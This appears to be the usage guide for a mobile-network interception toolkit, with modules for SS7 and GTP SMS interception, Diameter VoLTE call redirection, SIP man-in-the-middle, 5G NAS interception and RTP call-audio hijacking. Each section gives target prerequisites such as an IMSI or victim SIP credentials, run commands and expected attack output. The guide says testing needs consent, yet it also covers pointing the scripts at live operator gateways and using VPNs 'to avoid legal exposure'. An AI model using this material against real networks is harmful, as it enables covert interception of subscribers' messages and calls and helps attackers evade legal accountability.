#Module	                                #Protocol	                                                                    # Target                                                                                                                         	#Use Case
1: SS7Interception                    	SS7	                                                                           2G/3G SMS                                                                                                                    Intercept legacy SMS
2: GTPInterception	                   GTPv2                                                                         	4G SMS                                                                                                                         Intercept LTE SMS
3: VoLTEInterceptor                   Diameter	                                                                      4G VoLTE	                                                                                                            Redirect/intercept calls
4: SIPMITM                             	SIP	                                                                         IMS (4G/5G)	                                                                                                        Modify SIP signaling

========================================================================================================================================================
1: Testing Guide FOR SS7Interception   
--------------------=========================================================-----------------------------------------------====================================================
#Prerequisites:

#SS7 network access (SIGTRAN link).
#Target IMSI (with written consent).

Python dependencies:
bash
pip install scapy gsm0338

Run:

bash
python3 ss7/interception.py

Expected Output:
[+] Connected to SS7 node at 127.0.0.1:2905
[+] Sent SMS interception request for IMSI: 123456789012345
[*] Intercepted SMS (Raw): 02 01 01 00...
[*] Decoded SMS: Hello, this is a test SMS.



============================================================================================================================
2: Testing Guide FOR gtp/interception.py 
=================================================================================================================================
Key Notes:

Requires PGW/SGW IP (from telecom operator).
Uses Scapy for GTP packet crafting.

GTP Interception:

bash

python3 gtp/interception.py

#Requires Open5GS PGW emulation.

B. Live Network (Authorized Testing)
Update IPs in all scripts:

ss7_ip: Live SS7 Gateway (e.g., 10.20.30.40).
gtp_gw_ip: Live PGW IP (e.g., 192.168.100.1).


#Legal Compliance:
Use VPN/Private Networks to avoid legal exposure.
Log all actions for audit trails.



================================================================================================================================================
3: Testing Guide FOR VoLTE Interception (Diameter)
======================================================================================================================================================
#Prerequisites:

HSS (e.g., OpenIMSCore) and P-CSCF (e.g., Kamailio) in lab.
IMSI of target subscriber.
Run:

bash
python3 diameter/interception.py

Expected Output:
[+] Sent malicious ULR for IMSI: 123456789012345
[+] VoLTE Call Intercepted: INVITE sip:target@ims...


====================================================================================================================================================================
4:.Testing Guide FOR  SIP MITM (IMS)
====================================================================================================================================================================
#Prerequisites:

IMS core with P-CSCF (e.g., OpenSIPS).
Victim UE SIP credentials.
Run:

bash
python3 sip/mitm.py


Expected Output:
[+] Redirected call from sip:target@ims to attacker
[+] Call established: sip:attacker@ims


====================================================================================================================================================================

5: Testing Guide FOR 5G NAS Interception (for 5G Standalone networks)
======================================================================================================================================================
Prerequisites:

AMF and gNodeB IPs (from 5G core).
SUPI (e.g., imsi-123456789012345).
Run:

bash
python3 5g/nas_intercept.py


Expected Output:
[+] Sent malicious NAS message for SUPI: imsi-123456789012345
[+] Intercepted NAS: SUPI=imsi-123456789012345



=============================================================================
6: RTP Hijacking (for call audio interception)
===========================================================================================================================
Prerequisites:

Target UE IP (VoLTE caller).
Wireshark installed (sudo apt install wireshark).
Run:

bash
python3 sip/rtphijack.py

Play Audio:

bash
wireshark call_audio.pcap  # Filter for RTP -> Play Stream
